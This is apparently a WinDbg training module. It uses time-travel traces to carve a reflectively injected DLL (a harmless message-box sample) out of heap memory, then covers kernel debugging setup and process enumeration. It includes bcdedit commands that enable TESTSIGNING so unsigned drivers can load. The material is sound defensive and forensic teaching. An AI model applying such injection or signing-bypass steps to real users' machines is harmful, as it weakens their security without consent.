The example used here retrieves the image from a [GitHub repository](https://github.com/HTB-Collab/Intro-to-WinDbg-Artefacts/blob/main/MessageBoxDLL.dll) (i.e., a remote server) and `loads it into the heap`, rather than into a virtual memory space created specifically for this purpose.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The sample used in here is <a href="/storage/modules/300/PE-Injector.zip">PE-Injector.exe</a>.</p>
    </div>
</div>

Once the payload has been retrieved, the injector makes several adjustments to the image, such as resolving function addresses through relocation, and then executes the image's entry point. The image is a DLL that, when executed, it displays a `MessageBox`:

![Popup message titled "Reflective DLL Injection" with text "Boooouhh!" and an "OK" button.](images/module-300-037.png)

We can generate a trace file for it, or we can follow along using the trace file located within the target (VM) at the location below: 

`C:\Tools\windbg-module\PE-Injector.run`


The Reflective DLL injector utilizes heap management functions such as [HeapAlloc](https://learn.microsoft.com/en-us/windows/win32/api/heapapi/nf-heapapi-heapalloc) and [HeapFree](https://learn.microsoft.com/en-us/windows/win32/api/heapapi/nf-heapapi-heapfree), which are visible within the list of imported functions:

```shell
0:000> !dh -i PE_Injector

	KERNEL32.dll
       <SNIP>
       00007FFB49B80D30  370 HeapFree
       00007FFB49B90300  232 GetCurrentProcess
       00007FFB49B83C10  5FF VirtualAlloc
       00007FFB49B88AE0  292 GetModuleHandleA
       00007FFB49B80E10  27D GetLastError
       00007FFB49B89460  3E4 LoadLibraryA
       00007FFB4AC0CB00  36C HeapAlloc 
       00007FFB49B83C30  2CD GetProcAddress
       00007FFB49B83310  3F2 LocalFree
```

Our goal is to determine where this injection occurred and how we can extract the injected PE. First, we will search for `heap allocations larger than 50 KB`, as this is a reasonable first size to look for when identifying large allocations that could accommodate PE images. We will also sort the allocations by their creation time using the `OrderBy` method. Here, we retrieve the start address of the allocated space, its size, and its start timestamp:

```shell
0:000> dx -g @$cursession.TTD.Data.Heap().Where(op => op.Action == "Alloc" && op.Size >= 50000).OrderBy(t => t.TimeStart).Select(op => new { Action = op.Action, Address = op.Address, Size = op.Size, Start = op.TimeStart })

========================================================================
=             = Action   = Address          = Size       = (+) Start   =
========================================================================
= [0x2c48]    - Alloc    - 0x2673365ee50    - 0x14874    - 5745:3AB    =
= [0x2c4b]    - Alloc    - 0x26736390080    - 0x161e4    - 5759:351    =
= [0x4086]    - Alloc    - 0x267363b21a0    - 0xf327     - 629D:13F    =
= [0x409c]    - Alloc    - 0x267363c14d0    - 0xd000     - 62CD:2B8    =
= [0x40a6]    - Alloc    - 0x26733670630    - 0xe000     - 62E2:2B8    =
= [0x40b0]    - Alloc    - 0x267363c14d0    - 0xe800     - 6302:210    =
= [0x40da]    - Alloc    - 0x26733670630    - 0xe800     - 6340:32D    =
= [0x436f]    - Alloc    - 0x267363cfce0    - 0x1856a    - 7707:3C     =
========================================================================
```

We previously observed that the function also imports `HeapFree`, which may be used  to deallocate memory from the heap at some point. Let's examine what data the program attempts to deallocate at the addresses we identified earlier. To do this, we will position ourselves at the function's `TimeStart`, meaning just before the deallocation occurs, and inspect the data present in the heap at that moment. For the address `0x267363c14d0`, we notice something particularly interesting:

```shell
0:000> dx -g @$cursession.TTD.Data.Heap().Where(p => p.Action == "Free" && p.Address == 0x267363c14d0).Select(op => new { Action = op.Action, Address = op.Address, TimeStart = op.TimeStart })

============================================================
=             = Action  = Address          = (+) TimeStart =
============================================================
= [0x4093]    - Free    - 0x267363c14d0    - 62BD:1B61     =
= [0x40a7]    - Free    - 0x267363c14d0    - 62E7:149F     =
============================================================

0:000> !tt  62BD:1B61  
Setting position: 62BD:1B61
(24d4.957c): Break instruction exception - code 80000003 (first/second chance not available)
Time Travel Position: 62BD:1B61
ntdll!RtlFreeHeap:
00007ffb`4ac0afb0 48895c2408      mov     qword ptr [rsp+8],rbx ss:000000a8`b0afe8c0=000000000000c000

0:000> db 0x267363c14d0
00000267`363c14d0  4d 5a 90 00 03 00 00 00-04 00 00 00 ff ff 00 00  MZ..............
00000267`363c14e0  b8 00 00 00 00 00 00 00-40 00 00 00 00 00 00 00  ........@.......
00000267`363c14f0  00 00 00 00 00 00 00 00-00 00 00 00 00 00 00 00  ................
00000267`363c1500  00 00 00 00 00 00 00 00-00 00 00 00 f0 00 00 00  ................
00000267`363c1510  0e 1f ba 0e 00 b4 09 cd-21 b8 01 4c cd 21 54 68  ........!..L.!Th
00000267`363c1520  69 73 20 70 72 6f 67 72-61 6d 20 63 61 6e 6e 6f  is program canno
00000267`363c1530  74 20 62 65 20 72 75 6e-20 69 6e 20 44 4f 53 20  t be run in DOS 
00000267`363c1540  6d 6f 64 65 2e 0d 0d 0a-24 00 00 00 00 00 00 00  mode....$.......
```

The structure of the DOS header is recognizable, and it appears to contain a PE object! Let's attempt to parse it:

```shell
0:000> dt _IMAGE_DOS_HEADER 0x267363c14d0 e_magic e_lfanew
ntdll!_IMAGE_DOS_HEADER
   +0x000 e_magic  : 0x5a4d
   +0x03c e_lfanew : 0n240

0:000> dt _IMAGE_NT_HEADERS64 0x267363c14d0+0n240
ntdll!_IMAGE_NT_HEADERS64
   +0x000 Signature        : 0x4550
   +0x004 FileHeader       : _IMAGE_FILE_HEADER
   +0x018 OptionalHeader   : _IMAGE_OPTIONAL_HEADER64

0:000> dt _IMAGE_OPTIONAL_HEADER64 0x267363c14d0+0n240+0x18 Magic
ntdll!_IMAGE_OPTIONAL_HEADER64
   +0x000 Magic       : 0x20b
```

Now, let's attempt to dump the contents of the memory space directly into a dump file. We will dump the size of the first allocation, which is `0xd000` (53,248) bytes:

```shell
0:000> .writemem C:\Dumps\image.dmp 0x267363c14d0 Ld000
```

We can now analyze this dump statically to gain further insights into the payload's behavior. 

However, in the case, we've examined so far, all we needed to do was inspect the memory the program was about to release, and we discovered the PE representing the DLL that triggers the `MessageBox`. One limitation of this approach is that we cannot be certain the PE image was fully constructed before the call to `HeapFree` occurred. The second issue is: what if the code never calls `HeapFree`? In fact, it doesn't need to: its main purpose is to execute the PE in memory. Malware does not necessarily adhere to proper memory management practices. So, `how can we reach a state where the entire injected PE is fully present in memory?` Let's explore this using a different approach.

Let's revisit the table showing allocations larger than 50 KB:

```shell
0:000> dx -g @$cursession.TTD.Data.Heap().Where(op => op.Action == "Alloc" && op.Size >= 50000).OrderBy(t => t.TimeStart).Select(op => new { Action = op.Action, Address = op.Address, Size = op.Size, Start = op.TimeStart })

========================================================================
=             = Action   = Address          = Size       = (+) Start   =
========================================================================
= [0x2c48]    - Alloc    - 0x2673365ee50    - 0x14874    - 5745:3AB    =
= [0x2c4b]    - Alloc    - 0x26736390080    - 0x161e4    - 5759:351    =
= [0x4086]    - Alloc    - 0x267363b21a0    - 0xf327     - 629D:13F    =
= [0x409c]    - Alloc    - 0x267363c14d0    - 0xd000     - 62CD:2B8    =
= [0x40a6]    - Alloc    - 0x26733670630    - 0xe000     - 62E2:2B8    =
= [0x40b0]    - Alloc    - 0x267363c14d0    - 0xe800     - 6302:210    =
= [0x40da]    - Alloc    - 0x26733670630    - 0xe800     - 6340:32D    =
= [0x436f]    - Alloc    - 0x267363cfce0    - 0x1856a    - 7707:3C     =
========================================================================
```

We choose the start address of the allocated region `0x267363c14d0` and look at the write accesses that have affected this heap region:

```shell
0:000> dx @$cursession.TTD.Memory(0x267363c14d0, 0x267363c14d0+0xe800, "w").Count(),d

[...] : 147862
```

There have been 147,862 write accesses to this region. Now, let's examine the distribution of the number of function calls that triggered a write access to the region:

```shell
0:000> dx -g @$cursession.TTD.Memory(0x267363c14d0, 0x267363c14d0+0xe800, "w").GroupBy(op => op.IP).Select(t => new { Count = (int)t.Count() }).OrderByDescending(t => t.Count)

===================================
=                     = Count     =
===================================
= [0x7ffb394d11fb]    - 147456    =
= [0x7ffb394d13e3]    - 37        =
= [0x7ffb394d13e7]    - 37        =
= [0x7ffb394d13ec]    - 37        =
= [0x7ffb394d13f1]    - 37        =
= [0x7ffb394d1416]    - 37        =
= [0x7ffb394d141e]    - 37        =
= [0x7ffb394d1426]    - 37        =
= [0x7ffb394d142e]    - 37        =
= [0x7ffb4ac14883]    - 4         =
= [0x7ffb4ac14886]    - 4         =
<SNIP>
```

A single function appears responsible for nearly all write accesses, specifically the function located at the address `0x7ffb394d11fb`. 

Let's determine which function this address corresponds to:

```shell
0:000> u 0x7ffb394d11fb L4

VCRUNTIME140!memcpy_repmovs+0xb 

00007ffb`394d11fb f3a4            rep movs byte ptr [rdi],byte ptr [rsi]
<SNIP>
```

It is the `memcpy_repmovs` function. `memcpy_repmovs` is an optimized version of the standard `memcpy`, designed to copy a block of memory from one location to another. It utilizes the `rep movs` instruction, a specialized x86 and x86-64 CPU instruction, to perform memory block copies more efficiently.

This function is particularly relevant to us because it is responsible for copying the bytes that constitute the PE file into the previously allocated heap block. Therefore, we will filter the write accesses to display only those performed by `memcpy_repmovs` and select the last entry among them, assuming it represents the final copy operation. This could allow us to retrieve the fully copied PE file:

```shell
0:000> dx @$cursession.TTD.Memory(0x267363c14d0, 0x267363c14d0+0xe800, "w").OrderBy(t => t.TimeStart).Select(p => new { IP = p.IP, TimeStart = p.TimeStart, TimeEnd = p.TimeEnd }).Where(p => p.IP == 0x7ffb394d11fb).Last()

    IP               : 0x7ffb394d11fb
    TimeStart        : 6309:21CB [Time Travel]
    TimeEnd          : 6309:21CB [Time Travel]
```

We can then position ourselves at the time of this operation and step to the function's return using `pt`. By doing so, we will have captured the last write operation, which originates from a copy, into the heap space that is expected to contain the PE image we are seeking:

```shell
0:000> !tt 6309:21CB
Setting position: 6309:21CB
(24d4.957c): Break instruction exception - code 80000003 (first/second chance not available)
Time Travel Position: 6309:21CB
VCRUNTIME140!memcpy_repmovs+0xb:
00007ffb`394d11fb f3a4            rep movs byte ptr [rdi],byte ptr [rsi]

0:000> pt
Time Travel Position: 6309:21CE
VCRUNTIME140!memcpy_repmovs+0xf:
00007ffb`394d11ff c3              ret
```

It's okay if you see an error (i.e. memcpy.asm not found). We'll write the file into disk and verify it. A simple trick to retrieve the maximum number of bytes is to set an absurdly large size, allowing us to read all bytes until we hit an invalid address:

```shell
0:000> .writemem C:\Dumps\dump.dmp 0x267363c14d0 L10000000
Writing 10000000 bytes.........................................................
Unable to read memory at 00000267`363ddcd0, file is incomplete
```

When we analyze the dump with a PE file inspector such as [PE-Bear](https://github.com/hasherezade/pe-bear), we can observe that the import table has been correctly resolved, indicating that the dump is likely complete and not corrupted:

![Imports table showing DLLs: USER32.dll, VCRUNTIME140.dll, ucrtbase.dll, KERNEL32.dll. Detailed entries for KERNEL32.dll functions like GetLastError and GetCurrentProcessId, with call via, thunk, and hint information.](images/module-300-040.png)

When we load the dump into IDA, we confirm that it is indeed `MessageBoxA` that has been called:

![Code snippet of DllMain function. Checks for debugger with CheckForDebuggerJustMyCode. If fdwReason equals 1, displays message box with "Boooouhh!" and "Reflective Dll Injection." Returns 1.](images/module-300-039.png)


# Introduction to Kernel Debugging

WinDbg provides the capability to debug the Windows kernel, whether it is the kernel of our `local machine` (the same machine where WinDbg is installed) or a `remote machine`, such as a virtual machine. Unlike traditional user-land debugging, which is limited to a single process, kernel debugging grants us access to a comprehensive and global view of the system. This allows us to control and inspect all aspects and internal structures of the operating system, offering an unparalleled level of power. Whether we are dealing with post-incident analysis, forensic investigation, vulnerability research, or simply in-depth analysis of an artifact's behavior in a sandbox, kernel debugging proves to be an indispensable tool. 

In WinDbg, we will find nearly all the features we are accustomed to, such as debugger objects, LINQ operators, and utility functions, but this time applied to the `entire Operating system`. In the following sections, we will take a look at some offensive techniques used by drivers or exploits targeting vulnerable malicious drivers to conceal their activity on the system and elevate their privileges. We will then approach these techniques from a defensive perspective, exploring how we can leverage various kernel structures to counter them and how LINQ methods will be highly useful in achieving this. 

Later in the module, we will also explore how to detect a user-mode defense evasion technique simply by identifying irregularities in specific kernel structures.

---

## Remote Kernel Debugging

For doing Remote Kernel debugging, we have two machines. One is our host which has the WinDbg (Debugger) installed, and other is the remote host (debugee) which we need to debug. We should be able to see two IP addresses when we try to spawn the target system for this section.

![Questions section with targets for WinDbg (debugger) and Remote VM (debuggee). IP addresses partially shown. Option to download VPN connection file.](images/module-300-042.png)

We'll be debugging via TCP/IP using what's known as [KDNET](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/setting-up-a-network-debugging-connection-automatically). However, note that [this isn't the only way to debug a kernel remotely](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/remote-debugging-using-windbg).

To debug the kernel of a Windows VM or a remote Windows machine via TCP/IP, first we need to take RDP of the remote VM directly from PwnBox, or from inside the debugger VM.

![Desktop with Remote Desktop Connection open for "Remote VM (Debuggee)." Windows Security dialog prompts for credentials to connect to IP 10.12.x.x. Options to remember credentials, with OK and Cancel buttons.](images/module-300-041.png)

Then, we can execute the following commands from an elevated command prompt on the remote host:

```shell
C:\Windows\system32> bcdedit -set TESTSIGNING ON
The operation completed successfully.

C:\Windows\system32> bcdedit /debug on
The operation completed successfully.
```


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that <code>TESTSIGNING</code> will allow any privileged process to load an unsigned driver into the OS kernel.
</p>
    </div>
</div>

Next, we execute the following command, specifying the IP address of the client machine (the host from which we will run WinDbg) and a port number. You can choose any number from 49152 through 65535. The recommended range is 50000 - 50039. 

A unique key will then be generated for us (if we don't enter one), or we can also specify one. For example, here we specified the key as f.f.f.f

```shell
C:\Windows\system32> bcdedit /dbgsettings net hostip:172.16.117.101 port:50000 key:f.f.f.f

Key=f.f.f.f
```

In some cases, we need to specify the network adapter we want to use for debugging. To do that, we can open Device Manager to determine the PCI bus, device, and function numbers for the adapter to use for debugging. 

![Device Manager showing network adapters. Selected: Intel(R) 82574L Gigabit Network Connection #2. Properties display device type, manufacturer (Intel Corporation), and location (PCI Slot 256, bus 27, device 0, function 0). Device status: working properly.](images/module-300-043.png)

These values are displayed in Device Manager under Location on the General tab. Then in an elevated command prompt, enter the following command, where `b`, `d`, and `f` are the bus number, device number, and function number of the adapter:

`bcdedit /set "{dbgsettings}" busparams b.d.f`

In our case, we use `27.0.0` as follows.

```shell
C:\Windows\system32> bcdedit /set {dbgsettings} busparams 27.0.0
The operation completed successfully.
```

We can verify the debugging setting using the command below:

`bcdedit /dbgsettings`

![Command prompt showing bcdedit commands. Hostname is "dbg-remote." Debug settings include busparams 27.0.0.0, key f.f.f.f, debugtype NET, host IP 172.16.117.101, port 50000, DHCP Yes. Operations completed successfully.](images/module-300-046.png)

Everything is good now. We can go back to the debuuger VM, open WinDbg and add the key and port details in it. In WinDbg, we navigate to "File" -> "Attach to Kernel" -> "Net", and provide the port number, the IP address of the virtual machine, and the key that was previously specified. We must ensure that the remote host is accessible from the network.

![Start debugging interface with options like "Attach to process" and "Attach to kernel." Net settings show port number 50000, key f.f.f.f, and "Break on connection" checked. Command prompt displays debug settings with matching key and port.](images/module-300-045.png)

Then reboot the remote host. And in few minutes, the kernel of remote machine should be under the control of our debugger.

![GIF showcasing the enablemenet of the kernel debugging settings and the connection in WinDbg.](images/module-300-044.gif)

When debugging a remote machine, the machine is frozen when the debugger resumes control (via Alt+Del, breakpoint, crash, etc.). 

---

## Local Kernel Debugging

Local Kernel Debugging involves the debugging of the kernel on the same machine where our debugger is installed. It can allow us to read memory input and output. We can freely read from user memory and kernel memory. We can also write to memory. 

However, local Kernel debugging doesn't allow to set breakpoints in the running local kernel. And not all commands are available in a local kernel debugging session. Typically, we cannot use any command that causes the local computer to stop, because we cannot resume operation once the operating system is paused. For example- we cannot use the `Execution` commands, `Breakpoint` commands, `Register display` commands, `Stack trace` commands  etc. 

To debug the kernel on the same machine where our debugger is installed, we'll need to enable Debug mode on our system. Execute the following commands from an elevated (privileged) console:

```shell
C:\Windows\system32> bcdedit /debug on
The operation completed successfully.

C:\Windows\system32> bcdedit /dbgsettings local
The operation completed successfully.
```

Then we initiate a reboot on our system. Once the system has rebooted, we navigate to "File" -> "Attach to Kernel" -> "Local" in WinDbg.

![Local kernel debugging tab with message: "No debugger configuration is required for local kernel debugging. Click OK below to start local kernel debugging."](images/module-300-047.png)

---

## Kernel Debugging 101

Let's take a closer look at how to analyze a `powershell.exe` process from the kernel's perspective. Begin by retrieving the Process ID (PID) of the current process. In PowerShell, we can obtain the console's PID using `$pid` variable:

```powershell
PS C:\htb> $pid
32088
```

We use the `!process` command to obtain detailed information about processes. This command allows us to identify processes by their names or IDs. For example, we can list processes running with a specific name, such as `powershell.exe`, by using the `!process` command as follows:

```shell
lkd> !process 0 0 powershell.exe
PROCESS ffff8002cf0940c0
    SessionId: 1  Cid: 0954    Peb: 8bf652a000  ParentCid: 4a50
    DirBase: 42b452002  ObjectTable: ffffc48ce71da680  HandleCount: 535.
    Image: powershell.exe

PROCESS ffff8002cfbc2080
    SessionId: 1  Cid: 7d58    Peb: f249fd9000  ParentCid: 6580
    DirBase: 270d9d002  ObjectTable: ffffc48cfda02600  HandleCount: 510.
    Image: powershell.exe
```

The two parameters passed to `!process` are the PID of the process we're looking for and the verbosity level of the information we wish to retrieve. When the PID is set to `0`, the command will search for all processes. In the example above, the verbosity level is set to `0` to retrieve the least amount of information about the found processes.

This output displays all instances of `powershell.exe` that are currently running. For each process, details such as the Session ID, Client ID (Cid), PEB address, and Handle Count are provided.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The CID (Client ID) of a process is no more than its PID.</p>
    </div>
</div>

We need to specify the PID in decimal form using the `0n` prefix to search for a process for which we know the PID. In the example below, the verbosity level is set to the minimum, i.e., `0`:

```shell
lkd> !process 0n32088 0

Searching for Process with Cid == 7d58
PROCESS ffff8002cfbc2080
    SessionId: 1  Cid: 7d58    Peb: f249fd9000  ParentCid: 6580
    DirBase: 270d9d002  ObjectTable: ffffc48cfda02600  HandleCount: 510.
    Image: powershell.exe
```

In the following example, we set the verbosity level to `1` to gather more detailed information, such as the process token and its execution time:

```shell
lkd> !process 00000000`00007d58 1

Searching for Process with Cid == 7d58
PROCESS ffff8002cfbc2080
    SessionId: 1  Cid: 7d58    Peb: f249fd9000  ParentCid: 6580
    DirBase: 270d9d002  ObjectTable: ffffc48cfda02600  HandleCount: 510.
    Image: powershell.exe
    VadRoot ffff8002ce286c40 Vads 204 Clone 0 Private 7604. Modified 16. Locked 3.
    DeviceMap ffffc48ce775b8b0
    Token                             ffffc48cef8fb8f0
    ElapsedTime                       00:04:06.206
    UserTime                          00:00:00.421
    KernelTime                        00:00:00.109
	<SNIP>
```

As with every Windows process, the process object `ffff8002cfbc2080` is associated with a kernel-mode data structure that represents a running process on Windows. This object can be interpreted in two ways:

- [EPROCESS (Executive)](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/ntos/ps/eprocess/index.htm): This is a kernel-mode data structure associated with the [Executive Subsystem](https://en.wikipedia.org/wiki/Architecture_of_Windows_NT#Kernel_mode:~:text=%5B10%5D-,Executive,-%5Bedit%5D), a core component of the Windows Kernel responsible for managing high-level system operations. The ``EPROCESS`` structure represents a process in the kernel and contains extensive information about it, including its memory layout (e.g., page tables and virtual address space), resource handles (e.g., files, threads), security context (e.g., token), and other metadata critical to the process's execution.

```shell
    lkd> dt _EPROCESS 0xffff8002cfbc2080
	
    nt!_EPROCESS
    +0x000 Pcb              : _KPROCESS
    +0x438 ProcessLock      : _EX_PUSH_LOCK
    +0x440 UniqueProcessId  : 0x00000000`00007d58 Void
    +0x448 ActiveProcessLinks : _LIST_ENTRY [ 0xffff8002`cc4de4c8 - 0xffff8002`c8b434c8 ]
    +0x458 RundownProtect   : _EX_RUNDOWN_REF
    +0x460 Flags2           : 0x200d014
    +0x460 JobNotReallyActive : 0y0
    +0x460 AccountingFolded : 0y0
    +0x460 NewProcessReported : 0y1
    +0x460 ExitProcessReported : 0y0
    +0x460 ReportCommitChanges : 0y1
    +0x460 LastReportMemory : 0y0
    <SNIP>
```


- [KPROCESS (Kernel)](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/ntos/ke/kprocess/index.htm): This is a lower-level structure associated with the [Windows Kernel](https://en.wikipedia.org/wiki/Architecture_of_Windows_NT#Kernel:~:text=%5B23%5D-,Kernel,-%5Bedit%5D), responsible for core system operations such as thread scheduling, synchronization, and hardware abstraction. The ``KPROCESS`` structure is embedded within the ``EPROCESS`` structure and focuses on the process's execution state, including details like scheduling priorities, quantum information, and the process's base priority. It provides a more granular view of how the process interacts with the kernel's scheduler and other low-level mechanisms.

```shell
    lkd> dt _KPROCESS 0xffff8002cfbc2080
	
    nt!_KPROCESS
    +0x000 Header           : _DISPATCHER_HEADER
    +0x018 ProfileListHead  : _LIST_ENTRY [ 0xffff8002`cfbc2098 - 0xffff8002`cfbc2098 ]
    +0x028 DirectoryTableBase : 0x00000002`70d9d002
    +0x030 ThreadListHead   : _LIST_ENTRY [ 0xffff8002`b8bb7378 - 0xffff8002`c1eea378 ]
    +0x040 ProcessLock      : 0
    +0x044 ProcessTimerDelay : 0
    +0x048 DeepFreezeStartTime : 0x0000010a`d6f1a659
    +0x050 Affinity         : _KAFFINITY_EX
    <SNIP>
```

The pointer to the `KPROCESS` representation of the process is the first element of `EPROCESS`.

```shell
lkd> dt _EPROCESS 0xffff8002cfbc2080 Pcb

+0x000 Pcb              : _KPROCESS
```

To switch the context to a specific process, we use the [.process](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-process--set-process-context-) command. This directs all subsequent user-mode-related commands to the specified process. We must provide the address of the process object to `.process`. Additionally, we will need to apply this focus to a process whose user-land virtual memory space we intend to read.

```shell
lkd> .process ffff8002cfbc2080

Implicit process is now ffff8002`cfbc2080
```

From now on, the focus will be on the `powershell.exe` process, and `@$curprocess` will now encapsulate the attributes of this process:

```shell
lkd> dx @$curprocess

@$curprocess                 : powershell.exe [Switch To]
    KernelObject     [Type: _EPROCESS]
    Name             : powershell.exe
    Id               : 0x7d58
    Index            : 0x0
    Handle           : 0xf0f0f0f0
    Threads         
    Modules         
    Environment     
    Attributes      
    Devices         
    Io
```

Just as we did earlier to list the modules loaded by a process in user mode, we will now list the drivers loaded by the kernel using the well-known `Debugger.Utility.Collections.FromListEntry` utility function.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>nt!PsLoadedModuleList</code> is a global variable in the Windows kernel that maintains a doubly linked list of all currently loaded kernel-mode modules, such as drivers and other system files, including <a href="https://en.wikipedia.org/wiki/Ntoskrnl.exe">ntoskrnl.exe</a>. This list, composed of objects of type <code>LIST_ENTRY</code>, is used by the operating system to track the locations and metadata of these kernel modules.</p>
    </div>
</div>

We know that the `InMemoryOrderLinks` member of `LDR_DATA_TABLE_ENTRY` is used to reference the previous and next elements, so it's this member that we'll use to traverse the chained list when creating the collection.

```shell
2: kd> dt _LDR_DATA_TABLE_ENTRY InMemoryOrderLinks
nt!_LDR_DATA_TABLE_ENTRY
   +0x010 InMemoryOrderLinks : _LIST_ENTRY
```

In this way, we can retrieve all the kernel modules using `FromListEntry` as follows. We specify the head of the list, which is `PsLoadedModuleList` (ensuring it is interpreted as `LIST_ENTRY`), the structure into which each element is to be interpreted, and the member of this structure that references the next and previous entries in the list:

```shell
lkd> dx @$kernelModules = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&nt!PsLoadedModuleList, "nt!_LDR_DATA_TABLE_ENTRY", "InMemoryOrderLinks")  
             
    [0x0]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x1]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x2]            [Type: _LDR_DATA_TABLE_ENTRY]
    [0x3]            [Type: _LDR_DATA_TABLE_ENTRY]
    <SNIP>	
```

This allows us to retrieve information about each entry, such as the module name specified by the `BaseDllName` member:

```shell
lkd> dx @$kernelModules.Select(p => ((wchar_t*)p.BaseDllName.Buffer))

    [0x0]            : 0xffffc789be402f60 : "\SystemRoot\system32\ntoskrnl.exe" [Type: wchar_t *]
    [0x1]            : 0xffffc789be403ea0 : "\SystemRoot\system32\hal.dll" [Type: wchar_t *]
    [0x2]            : 0xffffc789be403f00 : "\SystemRoot\system32\lkd.dll" [Type: wchar_t *]
    [0x3]            : 0xffffc789be403f60 : 
    <SNIP>
```

We can also use `FromListEntry` to enumerate all active processes in the kernel.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>nt!PsActiveProcessHead</code> is a global variable in the Windows kernel that maintains a linked list of all active processes currently running on the system. This list is used to keep track of process objects that represent running processes.</p>
    </div>
</div>

The `ActiveProcessLinks` member within the `EPROCESS` structure references the previous and next elements for each process.

```shell
2: kd> dt _EPROCESS ActiveProcessLinks

nt!_EPROCESS
   +0x448 ActiveProcessLinks : _LIST_ENTRY
```

![Diagram of three EPROCESS structures, each containing ActiveProcessLinks. Arrows labeled Flink and Blink connect the structures, indicating forward and backward links.](images/module-300-048.png)

We will use this member to traverse the linked list referencing active processes. We specify to `FromListEntry` the list head (referenced by `PsActiveProcessHead`), the structure into which each element is to be interpreted (i.e., `EPROCESS`), and the structure member used to traverse the list (i.e., `ActiveProcessLinks`).

The function will return a collection of elements of type `EPROCESS`, where each element represents an active process object:

```shell
lkd> dx @$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")

    [0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS]
    [0x2]            [Type: _EPROCESS]
    [0x3]            [Type: _EPROCESS]
    <SNIP>
```

We can then apply any type of filtering to these processes using LINQ methods. In the following example, we aim to search for all `powershell.exe` processes and retrieve their corresponding `EPROCESS` objects:

```shell
lkd> dx -g @$processList.Where(t => ((char*)t.ImageFileName).ToDisplayString("sb") == "powershell.exe").Select(p => new {Name = (char*)p.ImageFileName, EPROCESS = &p})

===============================================================================
=          = (+) Name                                 = (+) EPROCESS          =
===============================================================================
= [0x0]    - 0xffffe58e7a4c48e8 : "powershell.exe"    - 0xffffe58e7a4c4340    =
= [0x1]    - 0xffffe58e7a9f4628 : "powershell.exe"    - 0xffffe58e7a9f4080    =
===============================================================================
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><code>ToDisplayString("sb")</code> converts the <code>ImageFileName</code> field (a <code>char*</code> pointer) into a readable ASCII string. The <code>"s"</code> format specifies a string conversion, while <code>"b"</code> indicates that the characters are in bytes (ASCII, not UTF-16).</p>
    </div>
</div>

We can also search for processes that meet specific conditions, such as processes with more than one hundred active threads:

```shell
lkd> dx -g @$processList.Where(p => p.ActiveThreads > 100).Select(p => new { Name = (char*)p.ImageFileName, ActiveThreads = p.ActiveThreads })
===============================================================
=          = (+) Name                         = ActiveThreads =
===============================================================
= [0x0]    - 0xffffe58e66902628 : "System"    - 0xe5          =
=============================================================================
```

Here, we search for processes with a virtual size greater than or equal to 200 MB:

```shell
lkd> dx -g @$processList.Where(p => p.VirtualSize >= (200 * 1024 * 1024)).Select(p => new { Name = (char*)p.ImageFileName, VirtualSize = p.VirtualSize })
===========================================================================
=           = (+) Name                                 = VirtualSize      =
===========================================================================
= [0x0]     - 0xffffe58e6f6265e8 : "smss.exe"          - 0x2010279e000    =
= [0x1]     - 0xffffe58e6f8a3728 : "csrss.exe"         - 0x20105d90000    =
= [0x2]     - 0xffffe58e6fcc6628 : "wininit.exe"       - 0x20104332000    =
= [0x3]     - 0xffffe58e6fec16e8 : "csrss.exe"         - 0x201082bb000    =
= [0x4]     - 0xffffe58e6ffa3628 : "services.exe"      - 0x20104483000    =
= [0x5]     - 0xffffe58e6ffbf628 : "winlogon.exe"      - 0x2010667f000    =
= [0x6]     - 0xffffe58e6ffc58e8 : "lsass.exe"         - 0x20106738000    =

<SNIP>
```

Or even search for processes with a specific number of [locked pages](https://www.calcomsoftware.com/lock-pages-in-memory-and-throw-away-the-key/):

```shell
lkd> dx -g @$processList.Where(p => p.NumberOfLockedPages > 50).Select(p => new { Name = (char*)p.ImageFileName, NumberOfLockedPages = p.NumberOfLockedPages }),d

========================================================================
=        = (+) Name                              = NumberOfLockedPages =
========================================================================
= [0]    - 0xffffce8548d6d668 : "NisSrv.exe"     - 200                 =
= [1]    - 0xffffce8547585668 : "svchost.exe"    - 78                  =
========================================================================
```

We can also choose to execute a task after a breakpoint is triggered to inspect the parameters of kernel routines. In the following example, we set a breakpoint on [``NtAllocateVirtualMemory``](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntallocatevirtualmemory) and use ``.printf`` to display the six parameters of the kernel routine each time the breakpoint is hit, before resuming execution with ``g``. Pointer parameters are resolved using ``poi()``:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntallocatevirtualmemory">NtAllocateVirtualMemory</a> is the internal kernel routine that handles the memory allocation mechanism after the <code>NtAllocateVirtualMemory</code> system call is issued by <code>ntdll.dll</code>.</p>
    </div>
</div>

```shell
1: kd> bp nt!NtAllocateVirtualMemory ".printf \"NtAllocateVirtualMemory(0x%p, 0x%p, 0x%p, 0x%p, 0x%lu, 0x%lu)\\n\", @rcx, @rdx, @r8, poi(@r9), poi(@rsp+0x28), poi(@rsp+0x30); g"
```

Once the kernel execution has been summarized with `g`, we are notified of each call to `nt!NtAllocateVirtualMemory` with a view of its parameters:

```shell
2: kd> g

NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847a93e878, 0x0000000000000000, 0x0000000000008000, 0x4096, 0x4)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847a93e878, 0x0000000000000000, 0x0000000000003000, 0x4096, 0x260)
NtAllocateVirtualMemory(0xffffffffffffffff, 0xffffde847a93e820, 0x0000000000000000, 0x0000000000002000, 0x4096, 0x2)
